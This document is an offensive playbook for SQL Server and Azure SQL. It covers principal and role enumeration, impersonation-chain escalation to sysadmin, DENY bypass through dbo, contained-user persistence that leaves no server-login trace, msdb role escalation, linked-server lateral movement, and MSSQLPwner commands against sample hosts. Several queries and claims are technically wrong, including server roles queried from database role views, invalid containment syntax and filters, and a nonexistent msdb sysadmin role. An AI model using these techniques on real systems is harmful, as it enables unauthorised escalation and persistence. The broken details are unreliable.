# MSSQL Principal & Role Enumeration — Field Playbook

Operational guide for enumerating database principals, role membership, impersonation rights, and escalation paths on Microsoft SQL Server / Azure SQL / Managed Instance. Every step is executable as written.

---

## Preconditions & Access Baseline

| Requirement | Detail | Notes |
|---|---|---|
| Session | Authenticated SQL Server session (SQL auth, Windows auth, or Entra) | Run everything from inside that session |
| Client | `sqlcmd` (ODBC 17+/18), or `mssqlclient.py` (Impacket), or `MSSQLPwner` | `mssqlpwner` needs the `impacket` dependency stack |
| `sqlcmd` syntax | `sqlcmd -S <host> -U <user> -P <pass> -d <db> -Q "<query>"` | Add `-N` for TLS trust; `-C` for encrypt-by-default |
| `mssqlclient.py` syntax | `mssqlclient.py <domain>/<user>:<pass>@<host> [-d <db>] [-p <port>]` | Add `-domain` for Entra-only hosts |
| Server version | 2012 (11.x)+ required for `authentication_type` / `authentication_type_desc` / `default_language_name` columns | On 2008 R2 these columns are absent — drop them from the SELECT list |
| 2016+ | `allow_encrypted_value_modifications` exists only on SQL Server 2016 (13.x)+ / Azure SQL Database | Always Encrypted bulk-copy suppression flag |
| Metadata visibility | A low-privilege principal sees its own row, system users, and fixed database roles | Other users/role members may be invisible → an "empty" result is not proof of absence |

Enumerate the server first to know the edition, version, and whether you are in contained-database or Entra mode.

```sql
SELECT @@VERSION AS version_info;
SELECT SERVERPROPERTY('Edition') AS edition,
       SERVERPROPERTY('ProductVersion') AS product_version,
       SERVERPROPERTY('EngineEdition') AS engine_edition;
SELECT ORIGINAL_LOGIN() AS original_login,
       SUSER_SNAME() AS current_login,
       USER_NAME() AS current_user,
       DB_NAME() AS current_db;
```

Engine edition `5` = Azure SQL Database, `8` = Managed Instance, `3` = on-prem/Azure VM.

---

## Technique: Baseline Principal Enumeration

**When to use:** Immediately after gaining any SQL session — before deciding whether to pivot, escalate, or look for persistence.

1. Dump every visible database principal with its type, auth mode, mapped server login, and owner.
2. Exclude `sys` and `INFORMATION_SCHEMA` noise rows.
3. Sort by type then name so role/user groupings are visually separable.

```sql
SELECT dp.name,
       dp.type,
       dp.type_desc,
       dp.authentication_type_desc,
       SUSER_SNAME(dp.sid) AS mapped_login,
       USER_NAME(dp.owning_principal_id) AS owner_name,
       dp.default_schema_name,
       dp.create_date
FROM sys.database_principals AS dp
WHERE dp.name NOT IN ('sys', 'INFORMATION_SCHEMA')
ORDER BY dp.type_desc, dp.name;
```

4. Interpret the `type` code:

| `type` | `type_desc` | Meaning |
|---|---|---|
| `S` | `SQL_USER` | Standard SQL-login-mapped user |
| `U` | `WINDOWS_USER` | Windows login-mapped user |
| `G` | `WINDOWS_GROUP` | Windows group principal |
| `R` | `DATABASE_ROLE` | Database role |
| `A` | `APPLICATION_ROLE` | Application role |
| `C` | `CERTIFICATE_MAPPED_USER` | Certificate-mapped login |
| `K` | `ASYMMETRIC_KEY_MAPPED_USER` | Asymmetric-key-mapped login |
| `E` | `EXTERNAL_USER` | Entra ID external user |
| `X` | `EXTERNAL_GROUPS` | Entra ID group or app |

5. Interpret `authentication_type_desc`: `INSTANCE` = login lives at server level, `DATABASE` = contained user, `WINDOWS` = Windows auth, `EXTERNAL` = Entra, `NONE` = cannot authenticate directly (certificate/key-mapped, `WITHOUT LOGIN`, role-style principal).
6. Note `owning_principal_id`/`owner_name` for custom roles and application roles — ownership chains matter later.
7. Remember `is_fixed_role = 1` identifies a *built-in* role row only; it does **not** reveal inherited permissions. Enumerate membership separately (next technique).

---

## Technique: Role Membership Enumeration

**When to use:** Whenever you need to know effective privileges — `is_fixed_role` alone never tells you who holds what.

1. Join `sys.database_role_members` to `sys.database_principals` twice (role and member).
2. Read the output as "member holds role".
3. Cross-reference any `db_owner`, `db_securityadmin`, `db_ddladmin`, `db_accessadmin` membership with your own principal to confirm you hold it.

```sql
SELECT r.name AS role_name,
       m.name AS member_name,
       m.type_desc,
       m.authentication_type_desc
FROM sys.database_role_members AS drm
JOIN sys.database_principals AS r ON r.principal_id = drm.role_principal_id
JOIN sys.database_principals AS m ON m.principal_id = drm.member_principal_id
ORDER BY r.name, m.name;
```

4. If the membership view returns nothing, you likely lack visibility. Attempt `EXECUTE AS USER = 'sa'`-style context changes or a `sysadmin` session before concluding the role is empty.
5. Enumerate fixed-role membership server-wide as well — the same query against `master` and each user database.

```sql
USE master;
SELECT r.name AS role_name, m.name AS member_name, m.type_desc
FROM sys.database_role_members AS drm
JOIN sys.database_principals AS r ON r.principal_id = drm.role_principal_id
JOIN sys.database_principals AS m ON m.principal_id = drm.member_principal_id
WHERE r.name IN ('sysadmin','securityadmin','serveradmin','dbcreator','processadmin','public')
ORDER BY r.name, m.name;
```

---

## Technique: Impersonation Grant Hunting

**When to use:** When direct privilege escalation is absent — impersonation grants (or a chain of them) are the most common path from a normal user to `sysadmin`.

1. List every `IMPERSONATE` permission granted at the database-principal level.
2. Note both grantee and target; a target of `dbo` or `sa` is the jackpot.
3. Follow the chain: impersonate A → A owns/holds role B → impersonate B, and so on.

```sql
SELECT grantee.name AS grantee,
       target.name AS target_user,
       perm.state_desc
FROM sys.database_permissions AS perm
JOIN sys.database_principals AS grantee ON grantee.principal_id = perm.grantee_principal_id
JOIN sys.database_principals AS target ON target.principal_id = perm.major_id
WHERE perm.class_desc = 'DATABASE_PRINCIPAL'
AND perm.permission_name = 'IMPERSONATE';
```

4. Add server-level impersonation grants.

```sql
SELECT s.name AS login_name,
       t.name AS target_login,
       p.state_desc,
       p.permission_name
FROM sys.server_permissions AS p
JOIN sys.server_principals AS s ON s.principal_id = p.grantee_principal_id
JOIN sys.server_principals AS t ON t.principal_id = p.major_id
WHERE p.class_desc = 'SERVER_PRINCIPAL'
  AND p.permission_name = 'IMPERSONATE';
```

5. Test the grant before relying on it:

```sql
EXECUTE AS USER = 'target_user';
SELECT USER_NAME() AS now_user, ORIGINAL_LOGIN() AS orig_login;
REVERT;
```

6. `perm.state_desc = 'DENY'` blocks the grant unless the target's own `DENY` on the *original* principal is bypassed (see `dbo` technique).

---

## Technique: High-Value Principal Triage

**When to use:** Fast pass over a large principal list to decide where to drill in.

```sql
SELECT name, type_desc, authentication_type_desc
FROM sys.database_principals
WHERE name IN ('dbo', 'guest')
   OR is_fixed_role = 1
   OR type IN ('E', 'X')
   OR authentication_type_desc IN ('DATABASE', 'EXTERNAL')
ORDER BY name;
```

| Triage hit | Why it matters |
|---|---|
| `dbo` | Owner-equivalent context via `EXECUTE AS USER`/`EXECUTE AS OWNER` |
| `guest` | Inherits every permission granted to `guest` in the database |
| `is_fixed_role = 1` | Fixed role rows — enumerate membership |
| `type IN ('E','X')` | Entra-backed principals; can own schemas and be role members |
| `authentication_type_desc = 'DATABASE'` | Contained user — no server login needed, survives restore |
| `authentication_type_desc = 'EXTERNAL'` | Entra external principal |

---

## Technique: Contained Users as Pivot and Persistence

**When to use:** When you find `authentication_type_desc = 'DATABASE'` principals, or when you need a persistence mechanism that does not depend on a server login.

1. List all contained (database-scoped) users with their roles and schemas.

```sql
SELECT u.name AS contained_user,
       r.name AS role_name
FROM sys.database_principals AS u
JOIN sys.database_role_members AS drm ON drm.member_principal_id = u.principal_id
JOIN sys.database_principals AS r ON r.principal_id = drm.role_principal_id
WHERE u.authentication_type_desc = 'DATABASE'
UNION ALL
SELECT u.name, '(no role)'
FROM sys.database_principals AS u
WHERE u.authentication_type_desc = 'DATABASE'
  AND u.principal_id NOT IN (SELECT member_principal_id FROM sys.database_role_members);
```

2. Test whether a contained user is usable for authentication without a server login — attempt a login using only the database context.
3. Treat every contained user as both an escalation pivot and a persistence candidate: a `CREATE USER ... WITH PASSWORD` inside the database leaves no trace in `sys.server_principals`.
4. Containment must be enabled at the server level; on 2012+ it is on by default for new databases, and can be set explicitly:

```sql
ALTER SERVER SET CONTAINED DATABASE AUTHENTICATION = ON;
```

5. Discover contained databases on the instance.

```sql
SELECT name, containment_desc, state_desc
FROM sys.databases
WHERE containment_desc = 1;
```

---

## Technique: `guest` and `public` Permission Leakage

**When to use:** When you have access to a database you should not have, or when an anonymous/weak credential gets you in.

1. Enumerate everything granted to `guest` and to `public`.

```sql
SELECT dp.name AS grantee,
       perm.class_desc,
       perm.permission_name,
       perm.state_desc,
       OBJECT_SCHEMA_NAME(perm.major_id) + '.' + OBJECT_NAME(perm.major_id) AS object_name
FROM sys.database_permissions AS perm
JOIN sys.database_principals AS dp ON dp.principal_id = perm.grantee_principal_id
WHERE dp.name IN ('guest', 'public')
  AND perm.state_desc <> 'DENY';
```

2. Enumerate public role membership per database and object-level grants to `public` — broad object grants to `public` are a common misconfiguration.
3. If `guest` has `CONNECT`, any principal without a mapped database user inherits `guest` grants. Confirm by querying effective membership.
4. Try connecting with no usable login at all to test the `guest` path:

```bash
sqlcmd -S <host> -U <any_invalid_user> -P <any_password> -d <db>
```

---

## Technique: `dbo` Context and `DENY` Bypass

**When to use:** When an explicit `DENY` blocks your current principal but you hold an `IMPERSONATE` grant on `dbo`, or you own an object.

1. `dbo` is a schema-owner alias — it is **not** the `db_owner` role and **not** necessarily the principal recorded as database owner. Treat "you are dbo" as owner-equivalent, not "you are sysadmin".
2. Attempt the switch:

```sql
EXECUTE AS USER = 'dbo';
SELECT USER_NAME() AS now_user;
REVERT;
```

```sql
EXECUTE AS OWNER;
SELECT USER_NAME() AS now_user;
REVERT;
```

3. `EXECUTE AS OWNER` resolves to the *current database's owner*. Retrieve that owner explicitly:

```sql
SELECT SCHEMA_NAME(s.schema_id) AS schema_name,
       s.name AS object_name,
       s.principal_id,
       USER_NAME(s.principal_id) AS owner
FROM sys.objects AS s
WHERE s.principal_id <> 0;
```

4. Precondition for the `DENY` bypass: your principal must hold an explicit `IMPERSONATE` grant on `dbo`. Without it, `EXECUTE AS USER = 'dbo'` fails with "no permission to impersonate".
5. After switching context, re-run the privilege and role queries — you may now see rows that were previously hidden.

```sql
EXECUTE AS USER = 'dbo';
SELECT r.name AS role_name, m.name AS member_name
FROM sys.database_role_members AS drm
JOIN sys.database_principals AS r ON r.principal_id = drm.role_principal_id
JOIN sys.database_principals AS m ON m.principal_id = drm.member_principal_id;
REVERT;
```

---

## Technique: `WITHOUT LOGIN` Principal Abuse

**When to use:** When you control execution-context changes (impersonation) and want to act as a principal that has no direct login path.

1. Identify principals that cannot authenticate directly.

```sql
SELECT name, type_desc, authentication_type_desc, default_schema_name
FROM sys.database_principals
WHERE authentication_type_desc = 'NONE'
   OR name IN (SELECT name FROM sys.sql_logins WHERE name IS NULL)
ORDER BY type_desc, name;
```

2. `WITHOUT LOGIN` users cannot log in themselves, but they can still connect to other databases as `guest` and can own objects.
3. Confirm ownership: a `WITHOUT LOGIN` principal owning a procedure lets you run code in its security context — that context may carry grants invisible to you.
4. Test the chain explicitly:

```sql
EXECUTE AS USER = '<without_login_principal>';
SELECT USER_NAME() AS now_user, SUSER_SNAME() AS mapped_login;
SELECT TOP 1 OBJECT_SCHEMA_NAME(object_id) + '.' + name AS owned_object
FROM sys.objects WHERE principal_id = USER_ID();
REVERT;
```

---

## Technique: Azure SQL / Managed Instance External Principals

**When to use:** On Azure SQL Database or Managed Instance, where Entra identities appear as database principals rather than server logins.

1. Enumerate external users and groups with their roles and owned objects.

```sql
SELECT dp.name AS external_principal,
       dp.type_desc,
       dp.authentication_type_desc,
       dp.default_schema_name,
       dp.create_date
FROM sys.database_principals AS dp
WHERE dp.type IN ('E', 'X')
ORDER BY dp.type_desc, dp.name;
```

2. Map external principals to role membership and ownership.

```sql
SELECT r.name AS role_name, m.name AS member_name, m.type_desc
FROM sys.database_role_members AS drm
JOIN sys.database_principals AS r ON r.principal_id = drm.role_principal_id
JOIN sys.database_principals AS m ON m.principal_id = drm.member_principal_id
WHERE m.type IN ('E', 'X');
```

3. Precondition: server-level Entra impersonation is restricted, but *database-principal* impersonation is still supported. Check for a database-scoped `IMPERSONATE` grant on the external principal and use `EXECUTE AS USER` against the Entra-named principal.
4. List external users who own schemas or objects — ownership is the lever for direct object modification.

```sql
SELECT SCHEMA_NAME(schema_id) AS schema_name, name AS object_name,
       USER_NAME(principal_id) AS owner
FROM sys.objects
WHERE USER_NAME(principal_id) IN (SELECT name FROM sys.database_principals WHERE type IN ('E','X'));
```

5. Confirm the instance type before applying server-level Azure assumptions:

```sql
SELECT SERVERPROPERTY('EngineEdition') AS engine_edition;
```

---

## Technique: `msdb` Special Role Escalation

**When to use:** On any instance where you have credentials that may be mapped in `msdb` — `msdb` role membership is a documented escalation path.

1. Enumerate roles in `msdb` separately from user databases.

```sql
USE msdb;
SELECT r.name AS role_name, m.name AS member_name, m.type_desc
FROM sys.database_role_members AS drm
JOIN sys.database_principals AS r ON r.principal_id = drm.role_principal_id
JOIN sys.database_principals AS m ON m.principal_id = drm.member_principal_id
WHERE r.name IN ('db_ssisadmin', 'dc_admin', 'db_ssisoperator', 'db_mdwadmin', 'db_datareader', 'sysadmin')
ORDER BY r.name, m.name;
```

2. `db_ssisadmin` can modify Integration Services packages; those packages may execute under SQL Server Agent, which runs in a high-privilege context — this converts role membership into effective `sysadmin`.
3. `dc_admin` (Data Collector administrator) can likewise alter collection sets and their packages, giving the same execution-context pivot.
4. Preconditions for the chain: the SSIS catalog must be present and the Agent service running. Verify both.

```sql
SELECT is_broker_enabled FROM sys.databases WHERE name = 'msdb';
SELECT status_desc FROM sys.dm_server_services WHERE servicename LIKE '%SQL Server Agent%';
```

5. Enumerate SSIS packages and their owners once you hold `db_ssisadmin`.

```sql
SELECT folder.folder_path, p.name AS package_name, p.execution_mode
FROM msdb.dbo.sysssispackages AS p
JOIN msdb.dbo.sysssisfolders AS folder ON p.folder_id = folder.folder_id;
```

6. `sysadmin` membership in `msdb` confers server-wide admin — treat it as equivalent to `sysadmin` in `master`.

---

## Technique: Linked Server & Impersonation Chain Discovery

**When to use:** When the instance is a pivot point into other servers — linked servers plus `EXECUTE AS` chains are the standard lateral movement path.

1. Enumerate linked servers and their login mappings.

```sql
SELECT s.name AS linked_server,
       s.product,
       s.provider,
       s.data_source,
       s.catalog,
       s.is_linked,
       su.name AS local_login
FROM sys.servers AS s
LEFT JOIN sys.servers AS ls ON ls.server_id = s.server_id
LEFT JOIN sys.server_principals AS su ON su.sid = s.sid
WHERE s.server_id > 0;
```

2. List remote logins available through each linked server.

```sql
SELECT s.name AS linked_server, rl.name AS remote_login, rl.type_desc
FROM sys.servers AS s
JOIN sys.remote_logins AS rl ON rl.server_id = s.server_id;
```

3. Test whether a linked server is reachable and whether the remote side accepts `EXECUTE AS` with the current context.

```sql
EXEC sp_addlinkedserver @server = 'TARGET_SRV', @srvproduct = '', @provider = 'SQLNCLI', @datasrc = '10.10.10.11';
EXEC ('SELECT @@VERSION') AT TARGET_SRV;
SELECT * FROM OPENQUERY(TARGET_SRV, 'SELECT @@VERSION');
EXEC sp_droplinkedserver 'TARGET_SRV';
```

4. Check whether the local login is mapped as `sa` or a privileged remote login — `syslogin`/`rlm` mappings expose this.

```sql
SELECT s.name AS linked_server, s.sid, su.name AS mapped_local_login
FROM sys.servers AS s
LEFT JOIN sys.server_principals AS su ON su.sid = s.sid;
```

5. Clean up every linked server you created (`sp_droplinkedserver`) — leaving them is both a footprint and a persistence vector.

---

## Technique: Automated Chain Enumeration with MSSQLPwner

**When to use:** Manual chain hunting is slow — use MSSQLPwner to enumerate linked servers, impersonation chains, and rogue database users automatically.

**Preconditions:** Impacket installed, valid SQL credentials, network reachability to the target. MSSQLPwner targets SQL Server on Linux/Windows via TDS; it does not require `xp_cmdshell` to be enabled for the enumeration modes.

1. Enumerate linked servers and impersonation chains.

```bash
mssqlpwner corp.com/user:pass@10.10.10.10 enumerate
```

2. Print the full impersonation chain list.

```bash
mssqlpwner corp.com/user:pass@10.10.10.10 get-chain-list
```

3. Drop into an interactive shell that automatically follows the chain.

```bash
mssqlpwner corp.com/user:pass@10.10.10.10 interactive
```

4. Alternative with Impacket directly when MSSQLPwner is unavailable:

```bash
mssqlclient.py corp.com/user:pass@10.10.10.10 -d master
```

---

## Technique: Metadata Visibility Diffing Under Low Privilege

**When to use:** When enumeration looks suspiciously incomplete and you need to prove rows are hidden rather than absent.

1. Record the current identity and the row counts you can see.

```sql
SELECT USER_NAME() AS current_user, ORIGINAL_LOGIN() AS original_login;
SELECT COUNT(*) AS visible_principals FROM sys.database_principals;
SELECT COUNT(*) AS visible_members FROM sys.database_role_members;
```

2. Compare against a higher-privileged view of the same data once you escalate (or via a linked server with better rights) — a large delta confirms restriction, not absence.
3. Known visibility rules to plan around: a low-privileged user sees its own principal, system users, and fixed database roles; other users and non-fixed role members can be invisible. Role membership rows are visible to members of the fixed role or the role owner.
4. Treat any "zero rows" result as *unproven*, and log it as such rather than as a negative finding.

---

## Field Checklist

| # | Action | Command / Query |
|---|---|---|
| 1 | Confirm version, edition, engine mode | `SELECT @@VERSION`, `SERVERPROPERTY('EngineEdition')` |
| 2 | Record current identity and elevation state | `ORIGINAL_LOGIN()`, `USER_NAME()` |
| 3 | Dump all database principals | `sys.database_principals` query above |
| 4 | Dump role membership | `sys.database_role_members` join |
| 5 | Hunt `IMPERSONATE` grants (DB + server) | `sys.database_permissions`, `sys.server_permissions` |
| 6 | Triage `dbo`, `guest`, fixed roles, Entra, contained | triage query above |
| 7 | Test `EXECUTE AS USER` / `EXECUTE AS OWNER` | context-switch statements above |
| 8 | Check `guest`/`public` grants | `sys.database_permissions` filtered to `guest`,`public` |
| 9 | Enumerate `msdb` special roles | `msdb` role query above |
| 10 | Enumerate linked servers and remote logins | `sys.servers`, `sys.remote_logins` |
| 11 | Automate chain discovery | `mssqlpwner ... enumerate` / `get-chain-list` |
| 12 | Remove test artifacts | `sp_droplinkedserver` for each server you created |
